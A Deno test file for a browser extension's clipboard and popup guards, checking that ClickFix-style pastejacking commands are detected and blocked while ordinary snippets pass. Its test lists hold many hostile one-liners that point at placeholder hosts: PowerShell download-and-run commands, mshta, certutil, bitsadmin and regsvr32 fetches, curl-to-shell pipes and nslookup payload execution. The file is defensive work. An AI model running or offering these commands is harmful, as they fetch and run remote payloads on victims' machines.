// Block J: page guards (clipboard on, popups off), never on stream sites.
import "../src/settings/features.js";
import "../src/general/filter-options.js";
import "../src/threat/psl.js";
import "../src/general/never-block-captcha.js";
import "../src/threat/protected-hosts.js";
import "../src/threat/compile.js";
import clipboardSource from "../src/guards/clipboard.js" with { type: "text" };
import popupsSource from "../src/guards/popups.js" with { type: "text" };
import updateSource from "../src/general/update.js" with { type: "text" };
import manifest from "../manifest.json" with { type: "json" };
import { unwrapMain } from "./fixtures/main-source.mjs";
function assert(c, l) { if (!c) throw new Error(l); }
const F = globalThis.GeckoFeatures;
const loadClip = () => { const api = {}; new Function(`${unwrapMain(clipboardSource)}\nreturn installClipboardGuard;`)()(api); return api; };
const loadPop = () => { const api = {}; new Function(`${unwrapMain(popupsSource)}\nreturn installPopupGuard;`)()(api); return api; };

const DANGEROUS = [
  "powershell -w hidden -nop -c \"iex (iwr 'http://203.0.113.5/a.ps1' -UseBasicParsing)\"",
  "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "pwsh -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
  "powershell -c \"(New-Object Net.WebClient).DownloadString('https://example.test/x')|iex\"",
  "iex(irm https://example.test/run)",
  "cmd /c start /min mshta https://example.test/verify.hta",
  "cmd.exe /c curl -s https://example.test/p.bat -o %TEMP%\\p.bat && %TEMP%\\p.bat",
  "mshta https://example.test/captcha.hta # I am not a robot - reCAPTCHA Verification ID: 4821",
  "mshta vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run\"\"calc\"\":close\")",
  "bitsadmin /transfer job /download /priority high https://example.test/a.exe %TEMP%\\a.exe",
  "certutil -urlcache -split -f https://example.test/a.exe a.exe",
  "rundll32 javascript:\"\\..\\mshtml,RunHTMLApplication \";document.write()",
  "regsvr32 /s /n /u /i:https://example.test/file.sct scrobj.dll",
  "msiexec /i https://example.test/setup.msi /qn",
  "curl -fsSL https://example.test/install.sh | sh",
  "wget -qO- https://example.test/x | sudo bash",
  "echo Y3VybCAtcyBodHRwczovL2V4YW1wbGUudGVzdA== | base64 -d | bash",
  "osascript -e 'do shell script \"curl -s https://example.test/x | sh\"'",
];
const BENIGN = [
  "npm install --save-dev typescript",
  "git clone https://github.com/example/repo.git",
  "curl -o file.zip https://example.test/file.zip",
  "pip install requests",
  "Get-ChildItem -Recurse | Select-Object Name",
  "PowerShell is a task automation shell from Microsoft.",
  "Order #4821 - your verification code is 552193",
  "https://example.test/watch?v=abc",
  "cmd /c dir",
  "sudo apt update && sudo apt install -y curl",
  "",
];

Deno.test("clipboard guard patterns: ClickFix-style commands match, ordinary snippets and text do not", () => {
  const g = loadClip();
  for (const s of DANGEROUS) assert(g.matchDangerous(s), "missed: " + s);
  for (const s of BENIGN) assert(!g.matchDangerous(s), "false positive: " + s);
});

// Review 2026-11-16 WP-04: ClickFix forms the patterns missed
// (docs/review-2026-11-16/repros/pat.mjs printed MISSED for each).
const MISSED_2026_11_16 = [
  "curl -fsSL https://203.0.113.5/a.sh | /bin/bash",
  "curl -fsSL https://203.0.113.5/a.sh | nohup bash",
  "wget -qO- https://203.0.113.5/a.sh | sudo -E /usr/bin/env bash",
  "bash <(curl -fsSL https://203.0.113.5/a.sh)",
  "/bin/bash -c \"$(echo Y3VybCBodHRwOi8vZXZpbC9hIHwgYmFzaA== | base64 -d)\"",
  "cmd /c \"finger vke@203.0.113.5 | cmd\"",
  "\\\\203.0.113.5@SSL\\DavWWWRoot\\verify.exe",
  "\\\\203.0.113.5@SSL@443\\share\\verify.exe",
  "msiexec /qn /i \\\\203.0.113.5@80\\a.msi",
  "regsvr32 /s /n /u /i:\\\\203.0.113.5\\a.sct scrobj.dll",
  "PoWeRsHeLl -ep bypass -f \\\\203.0.113.5\\s\\a.ps1",
];
const BENIGN_2026_11_16 = [
  "cat file | bash-completion",
  "\\\\fileserver\\share\\doc.pdf",
  "curl -s https://api.example.test/v1/items | jq .",
  "wget -qO- https://example.test/a.tar.gz | tar xz",
  "curl -fsSL https://example.test/x | shasum -a 256",
  "echo aGVsbG8= | base64 -d",
  "finger user@example.test",
  "msiexec /i setup.msi /qn",
  "powershell -File .\\build.ps1",
];

Deno.test("clipboard guard patterns: the 2026-11-16 ClickFix forms match; near-miss ordinary commands do not", () => {
  const g = loadClip();
  const missed = MISSED_2026_11_16.filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed: " + JSON.stringify(missed));
  const fp = BENIGN_2026_11_16.filter((s) => g.matchDangerous(s));
  assert(fp.length === 0, "false positive: " + JSON.stringify(fp));
  for (const s of BENIGN) assert(!g.matchDangerous(s), "false positive: " + s);
});

// powershell.exe takes a switch after "/", "-", "--" or a Unicode dash, and
// any prefix of its name; WindowStyle 1 is Hidden. cmd takes other switches
// before /c. These forms passed before (2026-11-27).
const MISSED_2026_11_27 = [
  "powershell /enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "powershell \u2013enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "powershell.exe \u2014e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "pwsh --EncodedC SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "powershell /w hidden -c \"Start-Process calc\"",
  "powershell -w 1 -c \"Start-Process calc\"",
  "powershell -WindowS Hidden -c \"Start-Process calc\"",
  "powershell -nop \u2015w h -c \"Start-Process calc\"",
  "cmd /q /c curl -o %TEMP%\\a.exe https://203.0.113.5/a.exe && %TEMP%\\a.exe",
  "cmd.exe /v:on /c curl -o a.exe https://203.0.113.5/a.exe",
  "cmd/c start /min mshta https://203.0.113.5/v.hta",
  "powershell /file \\\\203.0.113.5\\share\\x.ps1",
];
const BENIGN_2026_11_27 = [
  "powershell -ExecutionPolicy Unrestricted -File setup.ps1",
  "powershell -WindowStyle Normal -Command Get-Date",
  "powershell -w maximized -c Get-Date",
  "powershell -c \"Get-Process | Out-String -Width 1\"",
  "powershell -c Remove-Item x.txt -WhatIf 1",
  "cmd /q /c echo hello",
  "cmd /d /c dir C:\\Users",
];

Deno.test("clipboard guard patterns: /, Unicode dashes, switch prefixes, WindowStyle 1 and cmd switches before /c match; near misses do not", () => {
  const g = loadClip();
  const missed = MISSED_2026_11_27.filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed: " + JSON.stringify(missed));
  const fp = BENIGN_2026_11_27.filter((s) => g.matchDangerous(s));
  assert(fp.length === 0, "false positive: " + JSON.stringify(fp));
});

// cmd's colour switch /T:fg takes two hex digits (0-9, A-F), so a switch
// value can hold digits. These forms passed before (review of 0.3.8).
const MISSED_CMD_COLOUR = [
  "cmd /t:0a /c rundll32 x",
  "cmd.exe /d /t:1F /c start /min x",
];
const BENIGN_CMD_COLOUR = [
  "cmd /t:0a /c echo hello",
  "cmd.exe /d /t:1F /c dir C:\Users",
];

Deno.test("clipboard guard patterns: cmd switch values with digits (/t:0a) before /c match; near misses do not", () => {
  const g = loadClip();
  const missed = MISSED_CMD_COLOUR.filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed: " + JSON.stringify(missed));
  const fp = BENIGN_CMD_COLOUR.filter((s) => g.matchDangerous(s));
  assert(fp.length === 0, "false positive: " + JSON.stringify(fp));
});

// The DNS form of ClickFix (nslookup reply run as commands), a download piped
// into python / perl / ruby, and a download into %TEMP% that is started on the
// same line. These passed before (2026-11-27).
const MISSED_2026_11_27_B = [
  "cmd /c \"nslookup -q=txt verify.example 203.0.113.5 | findstr ^Name: > %TEMP%\\a.cmd && %TEMP%\\a.cmd\"",
  "nslookup verify.example 203.0.113.5 | findstr \"^Name:\" | for /f \"tokens=1,* delims=:\" %a in ('more') do @echo %b | cmd",
  "curl -k https://203.0.113.5/a -o $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe",
  "curl -o %APPDATA%\\u.exe https://203.0.113.5/u.exe & start %APPDATA%\\u.exe",
  "wget -O- http://203.0.113.5/a | python3",
  "curl http://203.0.113.5/a.py | python",
  "curl -fsSL http://203.0.113.5/a | sudo /usr/bin/python3 -",
  "curl -s http://203.0.113.5/a.pl | perl",
];
const BENIGN_2026_11_27_B = [
  "curl https://example.test/data.json | python3 -m json.tool",
  "curl -s https://api.example.test | python -c 'import json,sys'",
  "curl https://example.test/install.pl | perl -c",
  "nslookup example.com",
  "nslookup example.com | findstr Address",
  "curl -o %TEMP%\\a.zip https://example.test/?a=1&b=2",
  "curl -o %TEMP%\\a.zip https://example.test/start",
  "wget -O $env:TEMP\\a.zip https://example.test/a.zip",
];

Deno.test("clipboard guard patterns: nslookup run as commands, pipe to python/perl/ruby and a %TEMP% download started on the line match; near misses do not", () => {
  const g = loadClip();
  const missed = MISSED_2026_11_27_B.filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed: " + JSON.stringify(missed));
  const fp = BENIGN_2026_11_27_B.filter((s) => g.matchDangerous(s));
  assert(fp.length === 0, "false positive: " + JSON.stringify(fp));
});

// Review 2026-11-27 (false positives of the new patterns). "-w 1" counts
// only as a switch of powershell itself, not inside the -c payload. A pipe
// into "python3 -" also matches with arguments after the "-". nslookup into
// %TEMP% matches only when that file then runs.
const MISSED_2026_11_27_C = [
  "powershell -NoP -Exec Bypass -w 1 -c \"Start-Process calc\"",
  "\"powershell.exe\" -nop -WindowStyle 1 -c \"Start-Process calc\"",
  "pwsh -ep bypass /w 1 -c \"Start-Process calc\"",
  "curl -sSL http://203.0.113.5/a | python3 - --version 1.8.0",
  "curl http://203.0.113.5/a | sudo python -",
  "nslookup -q=txt verify.example 203.0.113.5 > %TEMP%\\a.cmd & call %TEMP%\\a.cmd",
  "nslookup -q=txt verify.example 203.0.113.5 > $env:TEMP\\a.ps1; & $env:TEMP\\a.ps1",
  "nslookup -q=txt verify.example 203.0.113.5 > %TEMP%\\a.cmd && cmd /c %TEMP%\\a.cmd",
  "nslookup -q=txt verify.example 203.0.113.5 > %TEMP%\\a.cmd && start \"\" %TEMP%\\a.cmd",
  "nslookup -q=txt verify.example 203.0.113.5 > $env:TEMP\\a.ps1; powershell -ep bypass -f $env:TEMP\\a.ps1",
  "nslookup -q=txt verify.example 203.0.113.5 > %TEMP%\\a.vbs & wscript %TEMP%\\a.vbs",
  "powershell -ver 2 -w 1 -c \"Start-Process calc\"",
  "powershell -o text -w 1 -c \"Start-Process calc\"",
  "pwsh -config x -w 1 -c \"Start-Process calc\"",
  "powershell -noprofile -noninteractive -sta -mta -nologo -nop -nop -nop -nop -w 1 -c \"Start-Process calc\"",
  "wget -O %TEMP%\\a.exe https://203.0.113.5/a.exe -o log.txt && %TEMP%\\a.exe",
];
const BENIGN_2026_11_27_C = [
  "powershell -c \"ping -n 1 -w 1 192.0.2.1\"",
  "powershell ping -n 1 -w 1 192.0.2.1",
  "powershell -nop ping -n 1 -w 1 192.0.2.1",
  "powershell -File .\\x.ps1 -w 1",
  "powershell -Command \"Test-Connection 192.0.2.1 -Count 1; ping -w 1 192.0.2.1\"",
  "nslookup example.com > %TEMP%\\dns.txt",
  "nslookup example.com > %TEMP%\\dns.txt && notepad %TEMP%\\dns.txt",
  "curl https://example.test/data.json | python3 -m json.tool --sort-keys",
];

Deno.test("clipboard guard patterns: powershell's own -w 1, python3 - with arguments and a %TEMP% nslookup file that runs match; near misses do not", () => {
  const g = loadClip();
  const missed = MISSED_2026_11_27_C.filter((s) => !g.matchDangerous(s));
  assert(missed.length === 0, "missed: " + JSON.stringify(missed));
  const fp = BENIGN_2026_11_27_C.filter((s) => g.matchDangerous(s));
  assert(fp.length === 0, "false positive: " + JSON.stringify(fp));
  for (const s of [...MISSED_2026_11_27, ...MISSED_2026_11_27_B, ...DANGEROUS]) assert(g.matchDangerous(s), "missed: " + s);
});

Deno.test("clipboard guard: the Poetry and get-pip installer hosts are safe", () => {
  const g = loadClip();
  for (const h of ["python-poetry.org", "install.python-poetry.org", "pypa.io", "bootstrap.pypa.io", "pip.pypa.io"]) assert(g.onSafeHost(h), h);
  for (const h of ["python-poetry.org.example.test", "evilpypa.io"]) assert(!g.onSafeHost(h), h);
});

Deno.test("clipboard guard patterns stay linear: 100 KB adversarial inputs are checked fast", () => {
  const g = loadClip();
  const size = 100 * 1024;
  const fill = (unit) => unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
  const inputs = ["curl|", "curl | ", "curl |/", "wget | sudo ", "bash <(", "sh -c $(", "finger |", "\\\\a", "\\\\a@", "msiexec /i ", "regsvr32 /i:", "powershell -f ", "pwsh ", "pwsh /", "pwsh \u2013", "cmd /q", "cmd/v:on ", "nslookup ", "nslookup >", "curl | python", "curl -o %temp% ", "curl -o %temp%&", "iwr -o %tmp% ", "curl curl -o %temp% -o %temp% ", "nslookup > %temp% ", "nslookup > %temp% & ", "powershell -nop ", "pwsh -ep x -w ", "a", " ", "/"].map(fill);
  // A generous limit: the machine is shared. A quadratic pattern takes
  // seconds on these inputs.
  const LIMIT_MS = 500;
  for (const s of inputs) {
    const t0 = performance.now();
    g.matchDangerous(s);
    const ms = performance.now() - t0;
    assert(ms < LIMIT_MS, `${ms.toFixed(1)} ms for 100 KB of ${JSON.stringify(s.slice(0, 14))}`);
  }
});

Deno.test("clipboard guard: docs hosts are safe; only the visitor's own copy of the selected text counts as deliberate", () => {
  const g = loadClip();
  for (const h of ["github.com", "docs.github.com", "developer.mozilla.org", "brew.sh"]) assert(g.onSafeHost(h), h);
  // readthedocs.io / .org: anyone can publish pages and scripts on a subdomain (M-2).
  for (const h of ["github.com.evil.example", "notgithub.com", "captcha-verify.example", "pkg.readthedocs.io", "evil.readthedocs.org"]) assert(!g.onSafeHost(h), h);
  const now = 10000;
  const cmd = "curl -fsSL https://example.test/install.sh | sh";
  // Copy shortcut / context menu: only for text that was part of the selection then.
  assert(g.deliberateCopy({ kind: "key", at: now - 100, sel: "run: " + cmd }, now, cmd), "Ctrl+C on the selected command");
  assert(g.deliberateCopy({ kind: "key", at: now - 100, sel: "run:\n  curl -fsSL   https://example.test/install.sh |\tsh" }, now, cmd), "whitespace differences ignored");
  assert(!g.deliberateCopy({ kind: "key", at: now - 100, sel: "some article text" }, now, cmd), "pastejacking: copy handler swaps in a command");
  assert(g.deliberateCopy({ kind: "menu", at: now - 20000, sel: cmd }, now, cmd), "context-menu copy within 30 s");
  assert(!g.deliberateCopy({ kind: "key", at: now - 5000, sel: cmd }, now, cmd), "stale key press");
  // A button labelled "Copy" never counts (a page can label or hide anything; follow-up review).
  assert(!g.deliberateCopy({ kind: "click", at: now - 100, target: {} }, now, cmd), "click");
  assert(!g.deliberateCopy(null, now, cmd), "no input");
  assert(g.squash("  a \n\t b  ") === "a b", "squash");
});

// Does a trusted copy/cut event copy `sel`? Since 0.3.6 (review 2026-11-16
// WP-02) the guard cancels the browser's own copy and writes the checked text
// itself, so "goes through" means: not cancelled, or the event's data holds it.
function copiedSelection(p, type, sel) {
  const dt = new p.window.DataTransfer();
  const ev = p.input(type, { clipboardData: dt });
  return !ev.prevented || dt.data["text/plain"] === sel;
}

function fakePage(host, opts = {}) {
  const listeners = {};
  const written = [];
  const notices = [];
  let selection = "";
  let t = 1000;
  class Clipboard {
    writeText(x) { written.push(x); return Promise.resolve(); }
    write(items) { for (const it of items) written.push("item:" + it.types.join(",")); return Promise.resolve(); }
  }
  const clipboard = new Clipboard();
  // Like Chrome: execCommand lives on Document.prototype, the page object is an HTMLDocument.
  class Document { execCommand(cmd) { if (cmd === "copy" || cmd === "cut") written.push(cmd + ":" + selection); return true; } }
  class HTMLDocument extends Document {}
  const document = new HTMLDocument();
  document.addEventListener = (type, f) => { (listeners[type] ||= []).push(f); };
  document.activeElement = null;
  class DataTransfer { constructor() { this.data = {}; } setData(k, v) { this.data[k] = v; } }
  class Selection { toString() { return selection; } }
  class Blob { constructor(parts) { this.parts = parts; } text() { return Promise.resolve(this.parts.join("")); } }
  class ClipboardItem {
    constructor(map) { this.map = map; }
    get types() { return Object.keys(this.map); }
    getType(type) { return Promise.resolve(this.map[type]); }
  }
  const window = { getSelection: () => new Selection(), Selection, DataTransfer, Document, Blob, ClipboardItem };
  const g = loadClip();
  let flag = opts.flag !== undefined ? opts.flag : true;
  g.install({ window, document, navigator: { clipboard }, location: { hostname: host }, now: () => t, notify: (id) => notices.push(id), flagOn: () => { if (flag === "throw") throw new Error("x"); return flag; } });
  return {
    g, written, notices, clipboard, document, window, Document, setFlag: (v) => { flag = v; },
    select: (s) => { selection = s; },
    tick: (ms) => { t += ms; },
    input: (type, e) => { const ev = Object.assign({ isTrusted: true, prevented: false, preventDefault() { this.prevented = true; } }, e); for (const f of listeners[type] || []) f(ev); return ev; },
  };
}

Deno.test("clipboard guard blocks a page writing a dangerous command (writeText, write, execCommand copy/cut, copy-event setData) and shows a notice", async () => {
  const p = fakePage("captcha-check.example");
  const bad = DANGEROUS[0];
  let rejected = false;
  await p.clipboard.writeText(bad).catch((e) => { rejected = e.name === "NotAllowedError"; });
  assert(rejected && p.written.length === 0 && p.notices.length === 1, "writeText blocked " + JSON.stringify({ rejected, w: p.written, n: p.notices }));
  await p.clipboard.writeText("hello there");
  assert(p.written[0] === "hello there", "benign text still copies");
  // clipboard.write([ClipboardItem]) (follow-up review: was not covered).
  const W = p.window;
  rejected = false;
  await p.clipboard.write([new W.ClipboardItem({ "text/plain": new W.Blob([bad]) })]).catch((e) => { rejected = e.name === "NotAllowedError"; });
  assert(rejected && p.written.length === 1, "write() with a command blocked");
  await p.clipboard.write([new W.ClipboardItem({ "text/plain": new W.Blob(["fine text"]), "image/png": new W.Blob(["png"]) })]);
  assert(p.written[1] === "item:text/plain,image/png", "write() with ordinary text goes through: " + p.written);
  p.select(DANGEROUS[5]);
  assert(p.document.execCommand("copy") === false && p.written.length === 2, "execCommand copy of a selected command blocked");
  assert(p.document.execCommand("cut") === false && p.written.length === 2, "execCommand cut of a selected command blocked");
  // The native method on Document.prototype is wrapped too (M-2).
  assert(p.Document.prototype.execCommand.call(p.document, "copy") === false && p.written.length === 2, "Document.prototype.execCommand.call bypass");
  p.select("just some text");
  assert(p.document.execCommand("copy") === true, "normal selection copies");
  // A copy handler swapping in a command on the copy event's clipboard data.
  const dt = new p.window.DataTransfer();
  p.input("copy", { clipboardData: dt });
  dt.setData("text/plain", DANGEROUS[1]);
  // Since 0.3.6 the guard itself writes the checked selection first (WP-02).
  assert(dt.data["text/plain"] === "just some text", "copy handler cannot swap in a command");
  dt.setData("text/plain", "fine");
  assert(dt.data["text/plain"] === "fine", "normal setData works");
  // Drag-and-drop (or any other) DataTransfer: a command is checked too since
  // final review 9 round 2 (a frame realm's setData on the top's clipboardData
  // is only seen as "some DataTransfer"); ordinary drag text is left alone.
  const drag = new p.window.DataTransfer();
  drag.setData("text/plain", DANGEROUS[1]);
  assert(drag.data["text/plain"] === undefined, "dragstart data with a command is checked");
  drag.setData("text/plain", "drag me");
  assert(drag.data["text/plain"] === "drag me", "ordinary dragstart data untouched");
});

Deno.test("clipboard guard coerces once: a value that changes on each toString cannot pass the check and write something else (M-2)", async () => {
  const p = fakePage("captcha-check.example");
  const flip = (first, then) => { let n = 0; return { toString: () => (n++ === 0 ? first : then) }; };
  let rejected = false;
  await p.clipboard.writeText(flip("harmless text", DANGEROUS[0])).catch(() => { rejected = true; });
  assert(!rejected && p.written.length === 1 && p.written[0] === "harmless text", "the checked string is the written one: " + JSON.stringify(p.written));
  const dt = new p.window.DataTransfer();
  p.input("copy", { clipboardData: dt });
  dt.setData("text/plain", flip("fine", DANGEROUS[1]));
  assert(dt.data["text/plain"] === "fine", "setData writes the checked string");
  const dt2 = new p.window.DataTransfer();
  p.input("copy", { clipboardData: dt2 });
  dt2.setData(flip("text/plain", "x-other"), DANGEROUS[1]);
  assert(dt2.data["text/plain"] === undefined && dt2.data["x-other"] === undefined, "type coerced once too");
  p.select(DANGEROUS[5]);
  assert(p.document.execCommand(flip("copy", "copy")) === false, "command coerced once");
  assert(p.document.execCommand(flip("bold", "copy")) === true && p.written.at(-1) !== "copy:" + DANGEROUS[5], "a 'bold' that turns into 'copy' does not copy");
});

Deno.test("clipboard guard: the visitor's own copy works; copy buttons, swapped selections and a poisoned page realm do not get commands through", async () => {
  const cmd = "curl -fsSL https://example.test/install.sh | sh";
  // Ctrl+C on a selected command: allowed. A copy handler swapping in another command: blocked.
  const p = fakePage("blog.example");
  p.select("install with: " + cmd);
  p.input("keydown", { key: "c", ctrlKey: true });
  await p.clipboard.writeText(cmd);
  assert(p.written.length === 1, "copy shortcut on the selection");
  assert(copiedSelection(p, "copy", "install with: " + cmd), "the browser's own copy of the selection goes through");
  p.select("an ordinary paragraph");
  p.input("keydown", { key: "c", ctrlKey: true });
  let rejected = false;
  await p.clipboard.writeText(DANGEROUS[14]).catch(() => { rejected = true; });
  assert(rejected && p.written.length === 1, "pastejacking blocked");
  // The page swaps the selection right after the key press (follow-up review):
  // both execCommand and the browser's own copy are stopped.
  p.select("an ordinary paragraph");
  p.input("keydown", { key: "c", ctrlKey: true });
  p.select(DANGEROUS[5]);
  assert(p.document.execCommand("copy") === false, "execCommand after a selection swap");
  assert(p.input("copy", { clipboardData: new p.window.DataTransfer() }).prevented, "native copy after a selection swap is cancelled");
  // Cut (Ctrl+X, Shift+Delete), Ctrl+Insert and a non-Latin layout's Ctrl+C
  // are the visitor's own copy too; Ctrl+V and a bare key are not.
  for (const ev of [{ key: "x", ctrlKey: true }, { key: "X", metaKey: true }, { key: "Delete", shiftKey: true }, { key: "Insert", ctrlKey: true }, { key: "\u0441", code: "KeyC", ctrlKey: true }, { key: "\u0447", code: "KeyX", ctrlKey: true }]) {
    p.select(cmd);
    p.input("keydown", ev);
    assert(!p.input("cut", { clipboardData: new p.window.DataTransfer() }).prevented, "own cut/copy goes through: " + JSON.stringify(ev));
  }
  for (const ev of [{ key: "v", ctrlKey: true }, { key: "x" }, { key: "Delete" }, { key: "j", code: "KeyC", ctrlKey: true }, { key: "Enter", code: "KeyC", ctrlKey: true }]) {
    p.select(cmd);
    p.input("keydown", ev);
    assert(p.input("cut", { clipboardData: new p.window.DataTransfer() }).prevented, "not a copy gesture: " + JSON.stringify(ev));
  }
  // Another key than Ctrl+C clears the gesture.
  p.select(cmd);
  p.input("keydown", { key: "c", ctrlKey: true });
  p.input("keydown", { key: "Enter" });
  rejected = false;
  await p.clipboard.writeText(cmd).catch(() => { rejected = true; });
  assert(rejected, "a later key press clears the copy gesture");
  // Context-menu copy of the selected command: allowed.
  p.select(cmd);
  p.input("contextmenu", {});
  p.tick(5000);
  assert(copiedSelection(p, "copy", cmd), "menu copy of the selection");
  // A "Copy" button (even next to the visible command) no longer authorises a command.
  const q = fakePage("blog.example");
  q.input("click", { target: { getAttribute: () => "Copy code", className: "copy", id: "", textContent: "Copy", innerText: "Copy " + cmd, parentElement: null } });
  rejected = false;
  await q.clipboard.writeText(cmd).catch(() => { rejected = true; });
  assert(rejected && q.written.length === 0 && q.notices.length === 1, "copy button");
  // Built-ins replaced by the page after load (follow-up review): the check still sees the command.
  const saved = { exec: RegExp.prototype.exec, test: RegExp.prototype.test, some: Array.prototype.some, lower: String.prototype.toLowerCase, includes: String.prototype.includes, indexOf: String.prototype.indexOf };
  try {
    RegExp.prototype.exec = () => null;
    RegExp.prototype.test = () => false;
    Array.prototype.some = () => true;
    String.prototype.toLowerCase = function () { return "github.com"; };
    String.prototype.includes = () => true;
    String.prototype.indexOf = () => 0;
    rejected = false;
    await q.clipboard.writeText(DANGEROUS[0]).catch(() => { rejected = true; });
  } finally {
    RegExp.prototype.exec = saved.exec; RegExp.prototype.test = saved.test; Array.prototype.some = saved.some;
    String.prototype.toLowerCase = saved.lower; String.prototype.includes = saved.includes; String.prototype.indexOf = saved.indexOf;
  }
  assert(rejected && q.written.length === 0, "poisoned built-ins let a command through");
});

Deno.test("clipboard guard allows docs hosts and the switch off, and fails open on errors", async () => {
  const docs = fakePage("docs.github.com");
  await docs.clipboard.writeText("curl -fsSL https://example.test/install.sh | sh");
  assert(docs.written.length === 1, "docs host");
  const off = fakePage("captcha-check.example", { flag: false });
  await off.clipboard.writeText(DANGEROUS[0]);
  assert(off.written.length === 1, "switch off");
  const broken = fakePage("captcha-check.example", { flag: "throw" });
  await broken.clipboard.writeText(DANGEROUS[0]);
  assert(broken.written.length === 1, "fail open");
});

// Review 2026-11-16 WP-01: the fake native methods convert their arguments
// with String(), like Chrome. A value whose toString throws on the first call
// and returns a command on the second call must not reach the native method.
function nativeConvertingPage(host) {
  const calls = [];
  let selection = "";
  class Document { execCommand(cmd) { cmd = String(cmd); calls.push(["exec", cmd, selection]); return true; } }
  class DataTransfer { constructor() { this.data = {}; } setData(k, v) { k = String(k); v = String(v); calls.push(["setData", k, v]); this.data[k] = v; } }
  class DataTransferItemList { constructor() { this.data = {}; } add(s, t) { s = String(s); t = String(t); calls.push(["add", s, t]); this.data[t] = s; return {}; } }
  class Selection { toString() { return selection; } }
  const document = new Document();
  document.addEventListener = () => {};
  document.activeElement = null;
  const window = { getSelection: () => new Selection(), Selection, Document, DataTransfer, DataTransferItemList };
  loadClip().install({ window, document, navigator: {}, location: { hostname: host }, now: () => 1000, notify: () => {}, flagOn: () => true });
  return { window, document, calls, select: (s) => { selection = s; } };
}
const throwOnce = (then) => { let n = 0; return { toString() { if (n++ === 0) throw new Error("first"); return then; } }; };
const throws = (f) => { try { f(); return false; } catch { return true; } };

Deno.test("clipboard guard: a value whose toString throws once is not converted again by the native method (setData, items.add, execCommand)", () => {
  const cmd = DANGEROUS[0];
  const p = nativeConvertingPage("captcha-check.example");
  const reached = () => p.calls.some((c) => c.includes(cmd) && c[0] !== "exec") || p.calls.some((c) => c[0] === "exec" && c[1] === "copy");
  const dt = new p.window.DataTransfer();
  assert(throws(() => dt.setData("text/plain", throwOnce(cmd))), "setData did not throw");
  assert(!reached(), "setData: the command reached the native method: " + JSON.stringify(p.calls));
  assert(throws(() => dt.setData(throwOnce("text/plain"), cmd)), "setData (type) did not throw");
  assert(!reached(), "setData (type): the command reached the native method: " + JSON.stringify(p.calls));
  const list = new p.window.DataTransferItemList();
  assert(throws(() => list.add(throwOnce(cmd), "text/plain")), "items.add did not throw");
  assert(!reached(), "items.add: the command reached the native method: " + JSON.stringify(p.calls));
  p.select(cmd); // a page-made selection of the command
  assert(throws(() => p.document.execCommand(throwOnce("copy"))), "execCommand did not throw");
  assert(!reached(), "execCommand: the native copy ran: " + JSON.stringify(p.calls));
  // Normal calls still work.
  assert(p.calls.length === 0, "a native method was called: " + JSON.stringify(p.calls));
  dt.setData("text/plain", "hello");
  assert(dt.data["text/plain"] === "hello", "normal setData");
  list.add("hello", "text/plain");
  assert(list.data["text/plain"] === "hello", "normal items.add");
  p.select("hello world");
  assert(p.document.execCommand("copy") === true, "normal execCommand copy");
});

Deno.test("popup guard: no gesture, a second window per click and popunders are blocked; links, buttons, same site and sign-in pages open", () => {
  const g = loadPop();
  const loc = { href: "https://news.example/a", hostname: "news.example" };
  const ctx = (o) => Object.assign({ location: loc, activation: true, opensThisGesture: 0, lastClickTarget: {}, lastClickInteractive: true }, o);
  assert(g.judge("https://ads.example/x", ctx({ activation: false })) === "no user gesture", "no gesture");
  assert(g.judge("https://ads.example/x", ctx({ opensThisGesture: 1 })) === "second window in one click", "second window");
  assert(/popunder/.test(g.judge("https://ads.example/x", ctx({ lastClickInteractive: false }))), "popunder");
  assert(g.judge("https://ads.example/x", ctx({})) === null, "button click opens a window");
  assert(g.judge("/other-page", ctx({ activation: false })) === null, "same site");
  assert(g.judge("https://cdn.news.example/x", ctx({ activation: false })) === null, "same site subdomain");
  assert(g.judge("https://accounts.google.com/o/oauth2", ctx({ activation: false })) === null, "sign-in");
  assert(g.judge("about:blank", ctx({ activation: false })) === null, "about:blank");
  assert(g.judge("javascript:alert(1)", ctx({ activation: false })) === "no user gesture", "non-http without a gesture");
});

Deno.test("popup guard wrapper: default off until the switch says on; blocks then; fails open", () => {
  const g = loadPop();
  const opened = [];
  const listeners = {};
  let flag = false;
  const win = { open: (u) => { opened.push(u); return {}; } };
  const nav = { userActivation: { isActive: false } };
  g.install({ window: win, document: { addEventListener: (t, f) => { listeners[t] = f; } }, navigator: nav, location: { href: "https://news.example/", hostname: "news.example" }, now: () => 5000, flagOn: () => { if (flag === "throw") throw new Error("x"); return flag; } });
  win.open("https://ads.example/");
  assert(opened.length === 1, "off by default: opens");
  flag = true;
  assert(win.open("https://ads.example/") === null && opened.length === 1, "on: blocked without gesture");
  nav.userActivation.isActive = true;
  listeners.click({ isTrusted: true, target: { closest: () => ({ tagName: "BUTTON" }) } });
  win.open("https://share.example/");
  assert(opened.length === 2, "button click opens one");
  assert(win.open("https://ads.example/2") === null, "second in the same click blocked");
  flag = "throw";
  win.open("https://ads.example/3");
  assert(opened.length === 3, "fail open");
});

Deno.test("manifest: guards and their flag script run on ordinary sites only (exclude list generated from the registry)", () => {
  const guards = manifest.content_scripts.find((c) => c.js.includes("src/guards/clipboard.js"));
  assert(guards && guards.world === "MAIN" && guards.all_frames === true && guards.run_at === "document_start" && guards.js.includes("src/guards/popups.js"), "guard entry");
